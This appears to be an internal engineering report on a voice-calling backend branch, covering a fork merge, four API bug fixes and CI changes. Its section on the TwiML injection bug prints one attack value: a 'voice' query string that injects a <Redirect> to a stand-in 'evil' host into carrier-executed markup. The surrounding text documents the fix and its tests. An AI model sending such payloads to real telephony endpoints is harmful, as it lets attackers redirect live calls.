# Branch `merge/phase1b` — In-Depth Change Report

**Base:** `swapnil/v1.2` (`81327dc`) · **Head:** `fe015b3` · **Report date:** 2026-07-17
**Delta vs. trunk:** 62 files changed, +8,122 / −28
**Delta vs. `main`:** 103 files changed, +13,806 / −339 (main is still frozen at Phase 0, `874e637`)

---

## Executive summary

This branch does exactly two things, and it is important that they are understood as separate:

1. **A fork reconciliation merge** (`f9e95bd`) that joins a diverged sibling repository's 27-commit `feat/voice-agent-phase1b-complete` history into ours. It **parks 54 new files in-tree without wiring any of them up**. No file of ours was modified by it. It adds no working feature today.
2. **A four-bug fix commit** (`fe015b3`) from a live `curl` audit. This is the only part of the branch that changes runtime behaviour — and it is significant: it makes six previously-unreachable API endpoints work for the first time, and closes a markup-injection hole on a public unsigned endpoint.

There is also **uncommitted work in the tree** moving CI from SQLite to Postgres and adding a coverage ratchet.

The headline number — *"+8,122 lines"* — is misleading if read as *"+8,122 lines of new capability."* Roughly **7,500 of those lines are inert**: dead modules parked for later porting, plus documentation. The functional change on this branch is ~550 lines of bug fixes and ~400 lines of new tests.

### Status at a glance

| Dimension | State | Verified how |
|---|---|---|
| Test suite | **200 passing** (was 171) | `manage.py test` → `Ran 200 tests in 363.521s / OK` |
| Django system checks | Clean | `manage.py check` → `no issues (0 silenced)` |
| Migration consistency | Clean | `makemigrations --check --dry-run` → `No changes detected` |
| Migration leaves | `crm/0016`, `tenants/0006` | directory listing |
| Merged modules wired up | **0 of 9 view modules** | import-statement grep |
| Runtime behaviour changed by the merge | **None** | merge modified no existing file |
| Runtime behaviour changed by the bugfix | **6 endpoints + 2 TwiML renderers + 2 input paths** | diff review + test run |

---

## 1. Branch topology — what is in scope

```
main (874e637) ── Phase 0 only, frozen since 2026-07-15
  │
  └── swapnil/v1.2 (81327dc) ── Phases 1–7 (P0/P1/P2 hardening), 171 tests
        │
        └── merge/phase1b (fe015b3)  ◄── THIS BRANCH
              ├── f9e95bd  Merge fbnayem/at_ai_calling@feat/voice-agent-phase1b-complete
              └── fe015b3  Fix 4 API bugs found by a live curl audit
```

Everything in Phases 1–7 (tenant isolation, `SlotHold` confirmation gate, structured tool contract, recording hardening, call-quality evaluator, CI, …) predates this branch and is documented in `PROJECT_PROGRESS_REPORT_FULL.md`. **This report covers only the two commits above plus the uncommitted tree.**

---

## 2. Change 1 — The fork reconciliation merge (`f9e95bd`)

### 2.1 The problem

Two repositories diverged at `3545168` (2026-07-09) and then **independently reimplemented the same subsystems**:

| Fork | Commits since divergence | Scale |
|---|---|---|
| `fbnayem/at_ai_calling` — `feat/voice-agent-phase1b-complete` | 27 | 137 files, +13,108 / −463 |
| `swapnil/v1.2` (ours) | 16 | 58 files, +7,221 / −251 |

This is not a fast-forward and not a normal feature merge. Both sides wrote a `datetime_resolver.py` from scratch (an add/add conflict). Both added a `crm/0010` migration. Both added a `tenants/0004` — **and both `tenants/0004`s add `telnyx_tts_voice` to `tenantconfig`**, which is a duplicate-column error that `makemigrations --merge` cannot resolve.

### 2.2 The strategy

`swapnil/v1.2` is the trunk. All 171 tests were treated as a hard floor.

| Category | Decision | Rationale |
|---|---|---|
| **22 conflicting files** | Resolved **to ours** | `voice/tools.py`, `voice/agent.py`, `voice/state.py`, `crm/services/scheduling.py`, `api/views.py`, `config/settings.py`, frontend client/pages |
| **~28 auto-merged files** | **Reset to v1.2 content** | Git merged them cleanly *textually* but produced a **semantically broken tree** — `crm/models.py` ended up with **two `class CallAnalysis` definitions**; `tenants/urls.py` imported views needing models we don't have |
| **15 of their migrations** | **Removed** (crm 0010–0012, tenants 0004–0015) | The duplicate-column collision above |
| **Their test packages** | **Removed** (`crm/tests`, `tenants/tests`, `voice/tests`) | CI ran `manage.py test api crm tenants`, so they'd be discovered and fail against our contracts |
| **4 frontend pages** | **Removed** (LeadsBin, LiveCalls, Logs, Prompts) | `tsc` compiles every file under `src/`; they broke the build against our `client.ts` |

**Net result: no file of ours is modified by this merge, and nothing is deleted from our side.**

Anything removed is recoverable:
```bash
git show fbnayem/feat/voice-agent-phase1b-complete:<path>
```

### 2.3 What actually landed — 54 parked files

#### Category A — Speech-to-speech & evaluation (the real prize)

| File | Lines | Status (verified) |
|---|---|---|
| `voice/realtime.py` | 415 | **Imports OK, but NOT wired** — `relay_server.py` contains zero references to it, so the WebSocket route does not exist |
| `voice/eval/harness.py` | 311 | Imports OK |
| `voice/eval/checkers.py` | 336 | Imports OK |
| `voice/eval/scenarios.py` | 242 | Imports OK |
| `voice/eval/judge.py` | 148 | Imports OK |
| `voice/eval/report.py` | 154 | Imports OK |
| `voice/eval/runner.py` | 96 | Imports OK |
| `eval_results/baseline_bundled_efd023638d18.json` | 1,858 | Baseline fixture |
| `crm/management/commands/eval_agent.py` | 139 | `--help` works; **`--prompt` path fails** — lazily imports `AgentPrompt` at line 116 |

> **`voice/realtime.py` is the P1.6/P1.7 gap that `docs/FEATURE_MATRIX.md` marks "N/A — lives in a separate repo."** That claim is now false: fbnayem's fork **is** that repo, and this merge brings the file in. It cannot run yet — it does `from voice import agent, state, tenancy, tools`, all four of which are **ours** now, so it needs porting against our contracts.

#### Category B — Dead in-tree (not imported by anything, not routed)

Verified by import-statement grep across `api/`, `crm/`, `tenants/`, `voice/`, `config/`:

| File | Lines | Import status |
|---|---|---|
| `tenants/prompt_views.py` | 132 | **ImportError** — `cannot import name 'AgentPrompt' from 'crm.models'` |
| `tenants/team_views.py` | 74 | Not imported anywhere |
| `tenants/campaign_views.py` | 55 | Not imported anywhere |
| `tenants/onboarding_views.py` | 109 | Not imported anywhere |
| `tenants/template_views.py` | 84 | Not imported anywhere |
| `api/log_views.py` | 211 | Not imported anywhere |
| `api/dashboard_views.py` | 144 | Not imported anywhere |
| `api/billing.py` | 122 | Not imported anywhere |
| `voice/vision.py` | 83 | Not imported anywhere |
| `tenants/log_handler.py` | 80 | Not imported anywhere |
| `crm/management/commands/migrate_prompts.py` | 26 | **ImportError at module load** — `AgentPrompt` |

`tenants/urls.py` still imports only `admin_views, auth_views, config_views, kb_views, sheets_views, test_views` — **none of the nine new view modules are routed.** They are source parked for incremental porting, nothing more.

#### Category C — Support modules (import cleanly, partially referenced)

`crm/tasks_analysis.py` (245) · `crm/services/extract.py` (32) · `crm/utils/tzfmt.py` (37) · `tenants/permissions.py` (25) · `tenants/logctx.py` (38) · `tenants/fixtures.py` (42) · `tenants/webhooks.py` (48) · `utils/logging.py` (27) · `tenants/management/commands/{purge_system_logs,seed_demo_tenants}.py` · `crm/management/commands/seed_test_data.py`

#### Category D — Infrastructure & docs (inert, no code impact)

`backend/Dockerfile` (44) · `docker-compose.yml` (130) · `nginx/nginx.conf` (75) · 17 files under `docs/` including `docs/CHANGELOG.md` (548), `docs/deep_research_report.md` (425), and six `docs/business/*` sales/pricing/support docs · `CHANGELOG_REALTIME_API.md` · `CHANGELOG_VOICE_FIXES.md`

### 2.4 Honest assessment of the merge

**What it delivers:** joined history, +7,575 lines of their source parked in-tree for incremental porting, zero deletions from our side, and a green build.

**What it does not deliver:** any working feature. Realtime, the eval harness, the prompt A/B system, the log viewer, billing, and team management are all inert.

**The `AgentPrompt` fault line.** Removing their 15 migrations was correct (the duplicate-column collision was unresolvable), but it means the `AgentPrompt` model does not exist. Four artifacts depend on it and are broken until it is ported:
- `tenants/prompt_views.py` — ImportError on load
- `crm/management/commands/migrate_prompts.py` — ImportError on load
- `crm/management/commands/eval_agent.py` — fails at line 116 on the `--prompt` path
- The prompt A/B feature generally, which must be reconciled against **our** `CallLog.prompt_version` design

**Documentation correction owed:** `docs/FEATURE_MATRIX.md:17-18` states that `CallAnalysis` / `tasks_analysis.py` "never existed" and that Realtime "lives in a separate repo." Both exist in fbnayem's fork, which *is* that repo. The July 13 stakeholder document was describing it accurately.

### 2.5 Follow-up order (from the merge commit)

1. `voice/realtime.py` — port against our `agent`/`state`/`tenancy`/`tools`
2. `voice/eval/*` harness
3. `AgentPrompt` A/B vs. our `CallLog.prompt_version`
4. Reconcile the two `CallAnalysis` designs

---

## 3. Change 2 — Four API bugs found by a live curl audit (`fe015b3`)

**8 files changed, +547 / −28. Tests: 171 → 200 (+29).**

All four bugs were **pre-existing on `swapnil/v1.2`** — the merge changed no routed file. All four sat in code with **zero test coverage**, which is precisely why they shipped.

Every new test was verified **RED against the pre-fix tree** (fixes stashed, suite run, failure confirmed). A test that passes before the fix is not a regression test. **No existing test was modified.**

---

### Bug 1 — `/api/functions/*` were unauthenticatable (every Retell call 401'd)

**Severity: critical — six endpoints were 100% dead.**

**Root cause.** `DEFAULT_AUTHENTICATION_CLASSES = [JWTAuthentication]` in `config/settings.py` claims the `Bearer` scheme. Retell sends `Authorization: Bearer <RETELL_FUNCTION_TOKEN>` — not a JWT. simplejwt raised `InvalidToken` inside DRF's `initial()`, **before the view body ran**, so `verify_function_token` was unreachable for the exact header Retell sends.

**`AllowAny` does not help** — authentication runs *before* permissions. This is the misconception that let the bug hide: the views looked correctly configured.

**Fix.** `@authentication_classes([])` on all six `fn_*` views:

```python
@api_view(["POST"])
@authentication_classes([])   # MUST be below @api_view
@permission_classes([AllowAny])
def fn_check_availability(request):
    if not verify_function_token(request):
        return Response({"error": "unauthorized"}, status=401)
```

> **The decorator ordering is load-bearing.** Decorators apply bottom-up and `@api_view` reads `.authentication_classes` at decoration time. Placed *above* `@api_view` it silently no-ops. `test_function_views_declare_no_drf_authentication` pins this.

**Proof.** `Bearer <token>` returned `{"detail":"Given token not valid for any token type"}` (simplejwt's error, not ours) before; returns real slots now. A wrong token now correctly returns our `{"error":"unauthorized"}`.

Endpoints restored: `fn_check_availability`, `fn_book_appointment`, `fn_log_callback`, `fn_mark_dnc`, `fn_appointment_booking`, `fn_send_notification`.

---

### Bug 2 — TeXML/TwiML injection via `voice` (public, unsigned endpoint)

**Severity: high — attacker-controlled markup in a document a carrier executes.**

**Root cause.** `text` was sanitized; **`voice` was not**, and it was interpolated straight into an XML attribute:

```
?voice=x"/><Redirect>http://evil</Redirect><Say voice="y
```
…emitted a **valid** TeXML document containing an attacker-supplied `<Redirect>`.

**The real root cause is architectural:** the sample-TeXML builder existed in **two hand-maintained copies** (`api/views.py` and `voice/relay_server.py`), and only one sanitized anything. That divergence is why it went unnoticed — so the fix is a **single shared module**, `voice/twiml_safe.py`:

```python
SAFE_HANGUP = '<?xml version="1.0" encoding="UTF-8"?><Response><Hangup/></Response>'

def sample_twiml_xml(voice: str, text: str) -> str:
    if not is_known_voice(voice):
        logger.warning("sample_twiml: unknown voice id %r", (voice or "")[:80])
        return SAFE_HANGUP
    return ('<?xml version="1.0" encoding="UTF-8"?>'
            f'<Response><Say voice={quoteattr(voice)}>{escape(text)}</Say>'
            '<Pause length="1"/><Hangup/></Response>')
```

**Three deliberate design decisions, each with a stated reason:**

| Decision | Why |
|---|---|
| Unknown voice → `<Hangup/>`, **not** a 4xx | The consumer is a carrier; an error body gives it no TeXML to act on (same reasoning as `_handoff_twiml`'s default) |
| Unknown voice → **not** a default-voice fallback | That would record the *default* voice's audio and file it under the *requested* id — a mislabeled sample is worse than a missing one |
| Validation moved **before** the Telnyx side effect | The endpoint is unsigned; an unknown voice must not still buy an authenticated carrier API call by naming a `call_sid` |

**Three further issues found in the same pass — one worse than the reported bug:**

1. **`provider` came raw off `/voice/twiml`'s query string** — the unauthenticated endpoint the carrier fetches for **every call** — and was interpolated *before* the branch that reads it. Now allowlisted to `("twilio", "telnyx")` inside `_twiml`, so every caller is covered.
2. **`welcomeGreeting` was only quote-stripped.** It interpolates a lead's `first_name`. A lead named **"Tom & Jerry"** (entirely plausible from a Sheets import) emitted malformed XML and **killed that call**. Now `quoteattr()`-escaped.
3. **Voice ids are now allowlisted at render time too** — Django admin and env vars both bypass the DRF write-path validation. Here the policy inverts: **fall back and log rather than reject**, because a live call must not die over a bad config value.

> **`quoteattr()` supplies its own surrounding quotes** — the code must read `voice={...}`, never `voice="{...}"`. Getting this wrong reintroduces the bug.

---

### Bugs 3 & 4 — Unguarded `int()` on user input → HTTP 500

**Severity: medium — trivially triggerable 500s; one silent data-corruption path.**

Reported: `?days=abc`, `?limit=xyz` (`api/views.py`), `header_row="abc"` (`tenants/sheets_views.py`).

**Two vectors the original audit missed, both on the same endpoint:**

1. **`?lead_id=abc`** — the coercion happens *inside the ORM*, so it is invisible to a grep for `int(request`. Fixing only `days`/`limit` would have left `/api/availability` a live 500.
2. **`?days=10000000000`** — `int()` **succeeds**; `timedelta()` then raises `OverflowError`. A `try/except ValueError` around `int()` does **not** close this. `days` must be **clamped before the timedelta is built**. `get_slots`' own `MAX_BOOKING_WINDOW_DAYS` cap does not help — it is downstream.

```python
def _int_param(request, name, default, *, minimum, maximum):
    try:
        value = int(request.query_params.get(name, default))
    except (TypeError, ValueError):
        return default
    return max(minimum, min(value, maximum))
```

**The two endpoints deliberately behave differently:**

| Endpoint | Behaviour | Why |
|---|---|---|
| `/api/availability` | **Falls back** to the default | A read filter with a neutral default — matches every other query-param filter here |
| `POST /settings/sheets` | **Returns 400** | Persisted config a sync later acts on. Storing `1` when someone typed `"abc"` silently misreads their sheet **forever**, with no signal |

**`header_row` also closes a silent-corruption bug.** It is now bounded `1..1000`:

> `"0"` is a **truthy string**, so the old `int(data.get("header_row") or 1)` never fired its fallback — `0` was stored. `sheets_sync` reads `values[hr-1]`, i.e. `values[-1]` — **making the sheet's *last* row the header.**

The `days` clamp is `365`, not the 90-day booking window, and that is intentional: it is purely an overflow guard. Hardcoding `90` would silently under-serve a tenant configured with a longer window, since `get_slots` applies the per-tenant policy itself.

### 3.1 Tests added (+29)

| File | Purpose |
|---|---|
| `api/tests/test_function_endpoints.py` (109) | The six `fn_*` endpoints — auth reachable, wrong token → our 401, decorator-order pin |
| `api/tests/test_input_validation.py` (151) | Garbage/overflow/negative on `days`, `limit`, `lead_id`, `header_row` |
| `api/tests/test_pipeline.py` (+116) | TeXML injection, `&`-in-greeting, provider allowlist, voice fallback |

---

## 4. Change 3 — Uncommitted CI hardening (working tree)

Not yet committed. `.github/workflows/ci.yml` + `backend/requirements.txt`.

### 4.1 SQLite → Postgres 16

```yaml
services:
  postgres:
    image: postgres:16
    env: { POSTGRES_USER: postgres, POSTGRES_PASSWORD: postgres, POSTGRES_DB: ci }
    ports: ["5432:5432"]
    options: >-
      --health-cmd pg_isready --health-interval 10s
      --health-timeout 5s --health-retries 5
env:
  DATABASE_URL: "postgres://postgres:postgres@localhost:5432/ci"
```

> **This is the important one.** `select_for_update` **is a no-op on SQLite**. The double-booking concurrency guards in `create_booking` / `reschedule_booking` — the ones `SlotHoldConfirmationGateTests` and `RaceSafeRescheduleTests` exercise — could **only ever be truly verified on the engine production actually uses.** CI was previously green on a database that cannot express the guarantee under test.

### 4.2 Removing the app-label denylist

```diff
- run: python manage.py test api crm tenants --verbosity 1
+ run: coverage run --source=api,crm,tenants,voice manage.py test --shuffle --verbosity 1
```

> An explicit app-label list is **a denylist by omission**. `api crm tenants` silently **excluded `voice/`** — the relay, agent, tool contract and RAG — from every CI run to date. Passing no labels lets discovery walk the whole project, so `voice/` is covered and a test added to any package runs without editing the workflow. `--shuffle` surfaces inter-test coupling.

This also retires the discovery landmine noted in the progress report: `crm` and `tenants` contributed **zero** tests, so two-thirds of that label list was decorative.

### 4.3 Coverage ratchet

```yaml
- name: Coverage report
  run: |
    coverage report
    coverage report --fail-under=68
```
Plus `coverage==7.6.1` in `requirements.txt`. This is the first coverage measurement the project has ever had.

### 4.4 Untracked files present

`PROJECT_PROGRESS_REPORT_FULL.md` · `TODAY_CHANGES_2026-07-15.md` · `backend/.coverage`

> `backend/.coverage` is a **binary coverage database and should not be committed** — it belongs in `.gitignore`.

---

## 5. Verification — what was actually executed for this report

| Check | Command | Result |
|---|---|---|
| Full suite | `manage.py test` | **`Ran 200 tests in 363.521s — OK`** |
| System checks | `manage.py check` | `no issues (0 silenced)` |
| Migration drift | `makemigrations --check --dry-run` | `No changes detected` |
| Migration leaves | listing | `crm/0016`, `tenants/0006` — single leaves, as claimed |
| `AgentPrompt` exists? | `grep -c "class AgentPrompt" crm/models.py` | **`0` — does not exist** |
| `voice/realtime.py` imports | `import voice.realtime` | **OK** |
| `voice/realtime.py` routed? | `grep realtime voice/relay_server.py` | **No match — not wired** |
| `tenants/prompt_views.py` | `import tenants.prompt_views` | **ImportError: `AgentPrompt`** |
| `migrate_prompts` command | `manage.py migrate_prompts --help` | **ImportError: `AgentPrompt`** |
| `eval_agent` command | `manage.py eval_agent --help` | OK (imports `AgentPrompt` lazily at line 116) |
| `crm/tasks_analysis.py` | import | OK |
| `voice/eval/harness.py` | import | OK |
| 9 parked view modules | import-statement grep | **None imported anywhere** |

The suite was run on **SQLite** locally. Per §4.1, the concurrency guards it exercises are only meaningfully verified once the uncommitted Postgres CI change lands.

---

## 6. Risks & follow-ups

### 6.1 Flagged in the bugfix commit — read before deploying

> **Fix 1 makes six endpoints live for the first time.** They have never served a real request. Two specific hazards:
> - **`fn_appointment_booking` has no idempotency** and sends **real SMS + email** on every call. A retry double-sends.
> - **`FUNCTION_TOKEN` is a single global secret** with **no tenant scoping** in `_resolve_lead` — it carries no tenant identity, so `_resolve_lead(create=True)` creates leads with `tenant=NULL`.
>
> **Confirm `RETELL_FUNCTION_TOKEN` is a real secret before these become reachable.**

> **The Django API and the FastAPI relay must ship together.** The TeXML fix spans both (`api/views.py` and `voice/relay_server.py` now share `voice/twiml_safe.py`). Deploying one without the other reintroduces the divergence that caused the bug.

### 6.2 Explicitly deferred (not in `fe015b3`)

| Item | Why deferred |
|---|---|
| Unauthenticated `call_sid` → Telnyx API trigger | Needs signature verification — a different shape of fix; raise separately |
| `api/views.py:250` retell-webhook `lead_id` | Same unguarded-coercion class, different endpoint |
| `SheetSource.objects.filter(header_row__lt=1)` data migration | Pre-existing rows may hold the corrupt `0` value |

### 6.3 Merge debt

| Item | Blocker |
|---|---|
| `voice/realtime.py` | Imports our `agent`/`state`/`tenancy`/`tools`; needs porting + a relay route |
| `voice/eval/*` | Depends on the above for anything end-to-end |
| `AgentPrompt` model | Blocks `prompt_views`, `migrate_prompts`, `eval_agent --prompt` |
| Two `CallAnalysis` designs | Must be reconciled before `tasks_analysis.py` can be wired |
| 9 dead view modules | Not routed; each needs porting against our `client.ts` / models |
| `docs/FEATURE_MATRIX.md:17-18` | States Realtime/`CallAnalysis` "never existed" — now demonstrably false |

### 6.4 Observations from this review

- **`backend/.coverage` is untracked and should be gitignored**, not committed.
- **The parked modules are a real carrying cost.** ~1,000 lines of view code that does not import, is not routed, and is not tested now lives in the tree. It is recoverable from the fork branch either way (`git show fbnayem/…:<path>`), so the merge's own argument for keeping it in-tree — "incremental porting" — only pays off if the porting actually happens. If it stalls, this is dead weight that every future grep, refactor and `tsc` run pays for.
- **The coverage floor of 68% is a starting ratchet, not a target.** Given §2.3, a large share of the uncovered remainder is the parked code — so the number will read worse than the tested surface actually is, and porting or removing parked code will move it more than writing tests would.

---

## 7. Appendix — full file inventory

### 7.1 Modified by `fe015b3` (the only runtime changes on this branch)

| File | Δ | Change |
|---|---|---|
| `api/views.py` | +86/−19 | `@authentication_classes([])` ×6; `_int_param` helper; `sample_twiml` → shared renderer; `int()` guards on `lead_id` in `_resolve_lead`, `fn_log_callback`, `availability` |
| `voice/relay_server.py` | +47/−13 | `provider` allowlist; `quoteattr()` on greeting/params; render-time voice allowlist + fallback |
| `voice/twiml_safe.py` | +42 | **New** — the single shared safe renderer |
| `tenants/sheets_views.py` | +16/−2 | `header_row` validated `1..1000` before `create()`, returns 400 |
| `config/settings.py` | +8/−4 | Comment documenting why `AllowAny` ≠ no authentication |
| `api/tests/test_function_endpoints.py` | +109 | **New** |
| `api/tests/test_input_validation.py` | +151 | **New** |
| `api/tests/test_pipeline.py` | +116 | TeXML/injection/greeting/provider tests |

### 7.2 Added by `f9e95bd` — 54 files, all inert

**Voice/eval (9):** `voice/realtime.py` · `voice/eval/{__init__,checkers,harness,judge,report,runner,scenarios}.py` · `voice/vision.py`
**Tenants (10):** `campaign_views` · `fixtures` · `log_handler` · `logctx` · `onboarding_views` · `permissions` · `prompt_views` · `team_views` · `template_views` · `webhooks`
**API (3):** `billing` · `dashboard_views` · `log_views`
**CRM (4):** `tasks_analysis` · `services/extract` · `utils/tzfmt` · `management/commands/{eval_agent,migrate_prompts,seed_test_data}`
**Tenants commands (2):** `purge_system_logs` · `seed_demo_tenants`
**Misc (3):** `utils/logging.py` · `eval_results/.gitignore` · `eval_results/baseline_bundled_efd023638d18.json`
**Infra (3):** `backend/Dockerfile` · `docker-compose.yml` · `nginx/nginx.conf`
**Docs (19):** `CHANGELOG_REALTIME_API.md` · `CHANGELOG_VOICE_FIXES.md` · `docs/{CHANGELOG,architecture,audit_report,deep_research_report,implementation_plan,platform_modules_and_recommendations,qa_checklist,runbooks,task,walkthrough}.md` · `docs/business/{customer_onboarding_checklist,help_center,pricing_and_packaging,sales_deck,sales_offer,support_playbook}.md`

---

*Report compiled from `git log`, full diff review, and live execution of the test suite, system checks, migration checks, and per-module import probes on 2026-07-17.*
